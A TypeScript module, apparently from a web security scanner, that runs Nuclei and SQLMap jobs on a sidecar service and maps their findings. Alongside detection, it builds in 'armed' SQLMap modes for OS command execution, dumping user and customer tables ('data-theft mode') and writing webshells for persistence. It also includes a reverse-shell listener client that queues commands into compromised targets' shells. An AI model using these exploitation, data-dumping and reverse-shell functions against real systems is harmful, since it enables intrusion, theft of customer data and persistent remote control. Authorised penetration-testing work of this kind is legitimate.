import type { FindingInput, Severity } from "../types";

const DEFAULT_TOOLS_URL = "http://parasiite-scanner:8090";

// Nuclei/SQLMap runs take 5–7 min. Rather than hold one long HTTP request open
// (which trips Node's built-in fetch/undici 300s headersTimeout and surfaces as
// an opaque "fetch failed"), we POST to /{tool}/start — which returns a job id
// instantly — then poll GET /job/{id}. Every request is sub-second, so no client
// timeout ever fires; the sidecar's own subprocess timeout governs the run.
const JOB_POLL_INTERVAL_MS = 5_000;
const JOB_MAX_WAIT_MS = 11 * 60_000; // ceiling per tool, just above sidecar's 600s
const REQ_TIMEOUT_MS = 20_000; // per start/poll HTTP call

export type ExternalToolFinding = FindingInput & { source: "nuclei" | "sqlmap" };

export type ToolsRunResult = {
  available: boolean;
  nuclei: {
    ok: boolean;
    findings: ExternalToolFinding[];
    note?: string;
    elapsedMs?: number;
    degraded?: boolean;
  };
  sqlmap: { ok: boolean; findings: ExternalToolFinding[]; note?: string; elapsedMs?: number };
  evidenceLines: string[];
};

function toolsBaseUrl(): string {
  return (process.env.SCANNER_TOOLS_URL || DEFAULT_TOOLS_URL).replace(/\/$/, "");
}

function serviceHeaders(init?: HeadersInit): Headers {
  const headers = new Headers(init);
  const token = process.env.SCANNER_TOOLS_TOKEN?.trim();
  if (token) headers.set("Authorization", `Bearer ${token}`);
  return headers;
}

function normalizeSeverity(raw: string | undefined): Severity {
  const s = (raw || "INFO").toUpperCase();
  if (s === "CRITICAL" || s === "HIGH" || s === "MEDIUM" || s === "LOW" || s === "INFO") return s;
  return "INFO";
}

async function toolsHealth(): Promise<{ ok: boolean; nuclei: boolean; sqlmap: boolean }> {
  try {
    const ctrl = new AbortController();
    // Generous: /health is a cheap presence check, but keep headroom so a briefly
    // loaded sidecar isn't misread as "unavailable" (which silently skips tools).
    const t = setTimeout(() => ctrl.abort(), 12_000);
    const res = await fetch(`${toolsBaseUrl()}/health`, { signal: ctrl.signal, headers: serviceHeaders() });
    clearTimeout(t);
    if (!res.ok) return { ok: false, nuclei: false, sqlmap: false };
    const data = (await res.json()) as { ok?: boolean; nuclei?: boolean; sqlmap?: boolean };
    return {
      ok: !!data.ok,
      nuclei: !!data.nuclei,
      sqlmap: !!data.sqlmap,
    };
  } catch {
    return { ok: false, nuclei: false, sqlmap: false };
  }
}

type ToolFindingRaw = {
  title?: string;
  severity?: string;
  category?: string;
  description?: string;
  evidence?: string;
  remediation?: string;
  references?: string[];
};

function mapFindings(
  rows: ToolFindingRaw[] | undefined,
  source: "nuclei" | "sqlmap"
): ExternalToolFinding[] {
  if (!Array.isArray(rows)) return [];
  return rows.slice(0, 40).map((r) => ({
    title: String(r.title || `${source} finding`).slice(0, 200),
    severity: normalizeSeverity(r.severity),
    category: String(r.category || source).slice(0, 120),
    description: String(r.description || r.title || "External scanner finding").slice(0, 4000),
    evidence: r.evidence ? String(r.evidence).slice(0, 4000) : null,
    remediation: r.remediation ? String(r.remediation).slice(0, 4000) : null,
    references: Array.isArray(r.references)
      ? r.references.map(String).slice(0, 10)
      : [],
    source,
  }));
}

export type ToolNetOptions = {
  headers?: Record<string, string>;
  proxy?: string;
  rateLimit?: boolean;
};

function headerLines(headers?: Record<string, string>): string[] {
  if (!headers) return [];
  return Object.entries(headers).map(([k, v]) => `${k}: ${v}`);
}

/** Short-timeout JSON fetch with one retry on transient connection failures. */
async function jsonFetch(
  path: string,
  init: RequestInit,
  timeoutMs = REQ_TIMEOUT_MS,
  signal?: AbortSignal
): Promise<Response> {
  let lastErr: unknown;
  for (let attempt = 0; attempt < 2; attempt++) {
    const ctrl = new AbortController();
    const onAbort = () => ctrl.abort();
    const t = setTimeout(() => ctrl.abort(), timeoutMs);
    if (signal?.aborted) ctrl.abort();
    else signal?.addEventListener("abort", onAbort, { once: true });
    try {
      return await fetch(`${toolsBaseUrl()}${path}`, { ...init, headers: serviceHeaders(init.headers), signal: ctrl.signal });
    } catch (e) {
      lastErr = e;
      if ((e as Error).name === "AbortError") throw e;
      if (attempt === 0) await new Promise((r) => setTimeout(r, 1_000));
    } finally {
      clearTimeout(t);
      signal?.removeEventListener("abort", onAbort);
    }
  }
  throw lastErr;
}

type JobResult = {
  findings?: ToolFindingRaw[];
  elapsedMs?: number;
  rawCount?: number;
  injectable?: boolean;
  dbms?: string;
  /** Parsed target command output; the legacy osCmd request field is not proof. */
  osCmdOutput?: string | null;
  /** Set by the sidecar when a bot challenge made SQLMap pointless to run. */
  challengeWall?: string | null;
  /** Dump-mode: true only when concrete table rows were parsed. */
  dumped?: boolean;
  /** Dump-mode: parsed table context + concrete rows, not a general log tail. */
  dumpTail?: string | null;
  /** File-write mode: true when the sidecar saw a successful write. */
  fileWritten?: boolean;
  fileDest?: string | null;
  /** SQL-query mode: parsed result rows (header row included). */
  sqlRows?: unknown;
  // Nuclei run-health telemetry (see server.py _parse_nuclei_stats).
  requests?: number | null;
  errors?: number | null;
  errorRate?: number | null;
  templatesLoaded?: number | null;
  percentComplete?: number | null;
  degraded?: boolean;
};

type JobPollOutcome =
  | { ok: true; result: JobResult }
  | { ok: false; detail: string; aborted?: boolean };

type JobControl = {
  signal?: AbortSignal;
  beforeRequest?: () => Promise<void>;
};

function isUsableAbortSignal(value: unknown): value is AbortSignal {
  return typeof value === "object" && value !== null &&
    typeof (value as AbortSignal).aborted === "boolean" &&
    typeof (value as AbortSignal).addEventListener === "function" &&
    typeof (value as AbortSignal).removeEventListener === "function";
}

function abortedOutcome(toolLabel: string): JobPollOutcome {
  return { ok: false, detail: `${toolLabel} cancelled.`, aborted: true };
}

function waitForNextPoll(signal?: AbortSignal): Promise<void> {
  if (!signal) return new Promise((resolve) => setTimeout(resolve, JOB_POLL_INTERVAL_MS));
  if (signal.aborted) return Promise.resolve();
  return new Promise((resolve) => {
    const onAbort = () => {
      clearTimeout(timer);
      signal.removeEventListener("abort", onAbort);
      resolve();
    };
    const timer = setTimeout(() => {
      signal.removeEventListener("abort", onAbort);
      resolve();
    }, JOB_POLL_INTERVAL_MS);
    signal.addEventListener("abort", onAbort, { once: true });
    // Close the small race between the first check and listener registration.
    if (signal.aborted) onAbort();
  });
}

/**
 * Kick off an async tool job (/{tool}/start) and poll /job/{id} until it is
 * done, errored, cancelled, or we hit the wall-clock ceiling. HTTP calls are
 * short; the caller's signal is deliberately not passed to fetch because a
 * locally-aborted POST could otherwise leave an unknown remote job running.
 */
async function runJob(
  startPath: string,
  body: unknown,
  toolLabel: string,
  control?: JobControl
): Promise<JobPollOutcome> {
  const signal = control?.signal;
  if (signal !== undefined && !isUsableAbortSignal(signal)) {
    return { ok: false, detail: `${toolLabel} cancellation signal is invalid.` };
  }
  const beforeRequest = control?.beforeRequest;
  if (beforeRequest !== undefined && typeof beforeRequest !== "function") {
    return { ok: false, detail: `${toolLabel} pre-request hook is invalid.` };
  }
  if (signal?.aborted) return abortedOutcome(toolLabel);

  try {
    // Reservation/denial always finishes before the remote job can be created.
    await beforeRequest?.();
  } catch (e) {
    if (signal?.aborted) return abortedOutcome(toolLabel);
    const detail = e instanceof Error ? e.message.slice(0, 500) : "Pre-request check failed.";
    return { ok: false, detail: `${toolLabel} pre-request check failed: ${detail}` };
  }
  if (signal?.aborted) return abortedOutcome(toolLabel);

  const startRes = await jsonFetch(startPath, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const startData = (await startRes.json().catch(() => ({}))) as {
    job_id?: string;
    detail?: string;
  };
  if (!startRes.ok || !startData.job_id) {
    if (signal?.aborted && startData.job_id) {
      await jsonFetch(`/job/${startData.job_id}`, { method: "DELETE" }).catch(() => null);
      return abortedOutcome(toolLabel);
    }
    return { ok: false, detail: startData.detail || `${toolLabel} start HTTP ${startRes.status}` };
  }
  const jobId = startData.job_id;
  const deadline = Date.now() + JOB_MAX_WAIT_MS;
  const cancelJob = async (): Promise<JobPollOutcome> => {
    // Deliberately do not use the caller's aborted signal for this request: the
    // sidecar must still receive DELETE so its actual subprocess is terminated.
    await jsonFetch(`/job/${jobId}`, { method: "DELETE" }).catch(() => null);
    return abortedOutcome(toolLabel);
  };

  while (Date.now() < deadline) {
    if (signal?.aborted) return cancelJob();
    await waitForNextPoll(signal);
    if (signal?.aborted) return cancelJob();
    let pollRes: Response;
    try {
      pollRes = await jsonFetch(`/job/${jobId}`, { method: "GET" }, REQ_TIMEOUT_MS, signal);
    } catch {
      // Transient blip mid-run — keep polling unless cancellation won the race.
      if (signal?.aborted) return cancelJob();
      continue;
    }
    const poll = (await pollRes.json().catch(() => ({}))) as {
      status?: string;
      result?: JobResult;
      detail?: string;
    };
    if (signal?.aborted) return cancelJob();
    if (!pollRes.ok) {
      if (pollRes.status === 404) {
        return { ok: false, detail: `${toolLabel} job expired before completion.` };
      }
      continue;
    }
    if (poll.status === "done") return { ok: true, result: poll.result || {} };
    if (poll.status === "error") {
      return { ok: false, detail: poll.detail || `${toolLabel} job failed.` };
    }
    if (poll.status === "cancelled") return abortedOutcome(toolLabel);
    // queued | running → keep polling.
  }
  return signal?.aborted
    ? cancelJob()
    : { ok: false, detail: `${toolLabel} did not complete within ${JOB_MAX_WAIT_MS / 1000}s.` };
}

export async function runNuclei(
  url: string,
  net?: ToolNetOptions
): Promise<{
  ok: boolean;
  findings: ExternalToolFinding[];
  note?: string;
  elapsedMs?: number;
  degraded?: boolean;
}> {
  try {
    const outcome = await runJob(
      "/nuclei/start",
      {
        url,
        // Include low so exposed panels / backups / default-login / misconfig
        // templates surface; info is excluded to avoid noise (waf/tech detect).
        severity: "low,medium,high,critical",
        tags: "cve,misconfig,exposure,vuln,xss,sqli,rce,lfi,ssrf,default-login,exposures,tokens",
        headers: headerLines(net?.headers),
        proxy: net?.proxy,
        // Even when politely paced, keep rate_limit above the sidecar's
        // concurrency threshold (>25) so Nuclei runs 25 workers and actually
        // finishes a broad template set within the timeout instead of stalling.
        rate_limit: net?.rateLimit ? 30 : undefined,
      },
      "Nuclei"
    );
    if (!outcome.ok) return { ok: false, findings: [], note: `Nuclei unavailable: ${outcome.detail}` };
    const r = outcome.result;
    const findings = mapFindings(r.findings, "nuclei");
    const reqs = typeof r.requests === "number" ? r.requests : null;
    const errs = typeof r.errors === "number" ? r.errors : null;
    const errPct =
      reqs && reqs > 0 && errs !== null ? Math.round((errs / reqs) * 1000) / 10 : null;
    const degraded = !!r.degraded;
    const statsBit =
      reqs !== null
        ? ` — ${reqs.toLocaleString()} requests` +
          (errs !== null ? `, ${errs} errors${errPct !== null ? ` (${errPct}%)` : ""}` : "") +
          (typeof r.templatesLoaded === "number" ? `, ${r.templatesLoaded} templates` : "")
        : "";
    const health = degraded
      ? " [DEGRADED — a large share of requests failed; a lack of findings here is not conclusive]"
      : reqs !== null
        ? " [ran clean]"
        : "";
    return {
      ok: true,
      findings,
      elapsedMs: r.elapsedMs,
      degraded,
      note: `Nuclei finished (${findings.length} finding(s), ${r.rawCount ?? 0} raw hits)${statsBit}${health}.`,
    };
  } catch (e) {
    return { ok: false, findings: [], note: `Nuclei unavailable: ${(e as Error).message}` };
  }
}

export async function runSqlmap(opts: {
  url: string;
  method?: "GET" | "POST";
  data?: string;
  param?: string;
  net?: ToolNetOptions;
  /** Escalate SQLMap coverage (level 5 / risk 3) — used only when a built-in
   *  probe already flagged this param, so the extra ~290 requests are justified.
   *  Some real injections (e.g. numeric MSSQL behind generic 500 error pages)
   *  are only confirmed at higher level/risk. */
  thorough?: boolean;
  /** Armed mode: escalate to OS command execution via the DBMS (sqlmap
   * --os-cmd). Mutually exclusive with the detection-only answers. */
  osCmd?: string;
  /** Armed data-theft mode: dump user/customer tables (capped). */
  dump?: boolean;
  /** Exact approved sample; requires dump mode and is capped to one row. */
  sampleDatabase?: string;
  sampleTable?: string;
  /** Armed persistence: webshell contents + destination for --file-write. */
  fileWrite?: string;
  fileDest?: string;
  /** Cooperative cancellation; an invalid signal fails before the POST. */
  signal?: AbortSignal;
  /** Budget/policy gate. Fully awaited before any remote job is started. */
  beforeRequest?: () => Promise<void>;
}): Promise<{
  ok: boolean;
  findings: ExternalToolFinding[];
  note?: string;
  elapsedMs?: number;
  aborted?: boolean;
  osCmdOutput?: string | null;
  /** Set when the sidecar's pre-flight saw a bot challenge and skipped SQLMap. */
  challengeWall?: string | null;
  /** Dump-mode: true only when concrete table rows were captured. */
  dumped?: boolean;
  /** Dump-mode: parsed table context + rows (not the general log tail). */
  dumpTail?: string | null;
  /** File-write mode: true when the sidecar saw "saved to" in the log. */
  fileWritten?: boolean;
  fileDest?: string | null;
}> {
  try {
    const outcome = await runJob(
      "/sqlmap/start",
      {
        url: opts.url,
        method: opts.method || "GET",
        data: opts.data,
        param: opts.param,
        level: opts.thorough ? 5 : 2,
        risk: opts.thorough ? 3 : 1,
        headers: headerLines(opts.net?.headers),
        proxy: opts.net?.proxy,
        delay: opts.net?.rateLimit ? 1 : undefined,
        os_cmd: opts.osCmd,
        dump: opts.dump,
        sample_database: opts.sampleDatabase,
        sample_table: opts.sampleTable,
        file_write: opts.fileWrite,
        file_dest: opts.fileDest,
      },
      "SQLMap",
      { signal: opts.signal, beforeRequest: opts.beforeRequest }
    );
    if (!outcome.ok) {
      return {
        ok: false,
        findings: [],
        aborted: !!outcome.aborted,
        note: outcome.aborted ? "SQLMap cancelled." : `SQLMap unavailable: ${outcome.detail}`,
      };
    }
    const findings = mapFindings(outcome.result.findings, "sqlmap");
    const wall = typeof outcome.result.challengeWall === "string" ? outcome.result.challengeWall : null;
    return {
      ok: true,
      findings,
      elapsedMs: outcome.result.elapsedMs,
      osCmdOutput: outcome.result.osCmdOutput ?? null,
      challengeWall: wall,
      dumped: !!outcome.result.dumped,
      dumpTail: typeof outcome.result.dumpTail === "string" ? outcome.result.dumpTail : null,
      fileWritten: !!outcome.result.fileWritten,
      fileDest: typeof outcome.result.fileDest === "string" ? outcome.result.fileDest : null,
      note: wall
        ? `SQLMap skipped: ${wall} bot challenge blocked the target (cannot test parameters behind an interactive challenge).`
        : outcome.result.injectable
          ? `SQLMap: injectable${outcome.result.dbms ? ` (${outcome.result.dbms})` : ""}.`
          : wall
            ? `SQLMap aborted early: ${wall} blocked the target.`
            : "SQLMap: no injectable parameters detected at capped risk/level.",
    };
  } catch (e) {
    return { ok: false, findings: [], note: `SQLMap unavailable: ${(e as Error).message}` };
  }
}

/**
 * Read-only SQL through an already confirmed injection (--sql-query).
 * Used for bounded schema enumeration and row dumps; every call is one job.
 */
export async function runSqlQuery(opts: {
  url: string;
  param?: string;
  query: string;
  signal?: AbortSignal;
  beforeRequest?: () => Promise<void>;
}): Promise<{ ok: boolean; rows: string[][]; note?: string }> {
  try {
    const outcome = await runJob(
      "/sqlmap/start",
      {
        url: opts.url,
        param: opts.param,
        level: 5,
        risk: 3,
        sql_query: opts.query,
      },
      "SQLMap",
      { signal: opts.signal, beforeRequest: opts.beforeRequest }
    );
    if (!outcome.ok) {
      return { ok: false, rows: [], note: outcome.detail ?? "SQL query job failed." };
    }
    const raw = outcome.result.sqlRows;
    const rows = Array.isArray(raw)
      ? raw.filter((row): row is string[] => Array.isArray(row)).map((row) => row.map((cell) => String(cell)))
      : [];
    return { ok: true, rows };
  } catch (e) {
    return { ok: false, rows: [], note: `SQL query unavailable: ${(e as Error).message}` };
  }
}
export async function runExternalTools(opts: {
  seedUrl: string;
  sqlmapTargets: Array<{ url: string; method?: "GET" | "POST"; data?: string; param?: string }>;
  headers?: Record<string, string>;
  proxy?: string;
  rateLimit?: boolean;
  /** Run SQLMap in thorough mode (level 5 / risk 3) on the top target — set when
   *  the built-in probes already found a SQLi indicator, so SQLMap should try
   *  hard to authoritatively confirm it and fingerprint the DBMS. */
  sqlmapThorough?: boolean;
}): Promise<ToolsRunResult> {
  const net: ToolNetOptions = { headers: opts.headers, proxy: opts.proxy, rateLimit: opts.rateLimit };
  const evidenceLines: string[] = [];
  const health = await toolsHealth();
  if (!health.ok) {
    evidenceLines.push(
      "External tools sidecar unavailable (SCANNER_TOOLS_URL). Continuing with built-in deep probes only."
    );
    return {
      available: false,
      nuclei: { ok: false, findings: [], note: "Sidecar unavailable" },
      sqlmap: { ok: false, findings: [], note: "Sidecar unavailable" },
      evidenceLines,
    };
  }

  evidenceLines.push(
    `Scanner tools online (nuclei=${health.nuclei}, sqlmap=${health.sqlmap}) via ${toolsBaseUrl()}`
  );

  if (opts.proxy) evidenceLines.push(`Routing tools via proxy: ${opts.proxy.replace(/\/\/[^@]*@/, "//***@")}`);
  if (opts.headers && Object.keys(opts.headers).length) {
    evidenceLines.push(`Custom headers applied: ${Object.keys(opts.headers).join(", ")}`);
  }

  const nucleiPromise = health.nuclei
    ? runNuclei(opts.seedUrl, net)
    : Promise.resolve({
        ok: false,
        findings: [] as ExternalToolFinding[],
        note: "Nuclei binary missing in sidecar",
      });

  let sqlmapPromise: Promise<{
    ok: boolean;
    findings: ExternalToolFinding[];
    note?: string;
    elapsedMs?: number;
    challengeWall?: string | null;
  }>;
  if (health.sqlmap && opts.sqlmapTargets.length) {
    const target = opts.sqlmapTargets[0]!;
    evidenceLines.push(
      `SQLMap target: ${target.method || "GET"} ${target.url}${target.param ? ` param=${target.param}` : ""}` +
        (opts.sqlmapThorough ? " (thorough: level 5 / risk 3 — built-in probe flagged this param)" : "")
    );
    sqlmapPromise = runSqlmap({ ...target, net, thorough: opts.sqlmapThorough });
  } else {
    sqlmapPromise = Promise.resolve({
      ok: false,
      findings: [] as ExternalToolFinding[],
      note: health.sqlmap ? "SQLMap skipped (no injectable-looking targets)." : "SQLMap binary missing in sidecar",
      challengeWall: null,
    });
  }

  const [nuclei, sqlmap] = await Promise.all([nucleiPromise, sqlmapPromise]);
  if (nuclei.note) evidenceLines.push(nuclei.note);
  if (sqlmap.note) evidenceLines.push(sqlmap.note);
  if (sqlmap.challengeWall) {
    evidenceLines.push(
      `SQLMap skipped: ${sqlmap.challengeWall} bot challenge intercepted the target — parameter testing behind an interactive challenge cannot succeed.`
    );
  }

  return { available: true, nuclei, sqlmap, evidenceLines };
}

// ---------------------------------------------------------------------------
// Reverse-shell listener client (armed exploits). The sidecar binds a port that
// compromised targets connect back to; the app can queue commands and poll the
// session transcript.
// ---------------------------------------------------------------------------

export interface ListenerSession {
  ok: boolean;
  token: string;
  port: number;
  connected?: boolean;
  connections?: string[];
  transcript?: string;
  error?: string;
}

/** Start a reverse-shell listener on the sidecar. Returns the token + port. */
export async function startListener(port: number, seconds = 120, force = false): Promise<ListenerSession | null> {
  try {
    const res = await jsonFetch("/listener/start", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ port, seconds, force }),
    });
    const data = (await res.json().catch(() => ({}))) as { ok?: boolean; token?: string; port?: number };
    if (!res.ok || !data.token) return null;
    return { ok: true, token: data.token, port: data.port ?? port };
  } catch {
    return null;
  }
}

/** Poll a listener session (transcript, connections, live status). */
export async function getListener(token: string): Promise<ListenerSession | null> {
  try {
    const res = await jsonFetch(`/listener/${token}`, { method: "GET" });
    if (!res.ok) return null;
    const data = (await res.json()) as {
      connected?: boolean;
      connections?: string[];
      transcript?: string;
      error?: string;
      port?: number;
    };
    return {
      ok: true,
      token,
      port: data.port ?? 0,
      connected: data.connected,
      connections: data.connections,
      transcript: data.transcript,
      error: data.error,
    };
  } catch {
    return null;
  }
}

/** Queue a command into a live shell session. */
export async function sendListenerCmd(token: string, cmd: string): Promise<boolean> {
  try {
    const res = await jsonFetch(`/listener/${token}/send`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ cmd }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

/** Full cumulative transcript for a listener session (untruncated). */
export async function getListenerHistory(token: string): Promise<string | null> {
  try {
    const res = await jsonFetch(`/listener/${token}/history`, { method: "GET" });
    if (!res.ok) return null;
    const data = (await res.json()) as { transcript?: string };
    return data.transcript ?? null;
  } catch {
    return null;
  }
}

/** Stop a listener and close its sessions. */
export async function stopListener(token: string): Promise<void> {
  await jsonFetch(`/listener/${token}/stop`, { method: "POST" }).catch(() => null);
}

/** The host a compromised target should connect back to (the sidecar's address
 * as seen from outside the Docker network — configurable for deployments). */
export function callbackHost(): string {
  return process.env.SCANNER_CALLBACK_HOST || "";
}
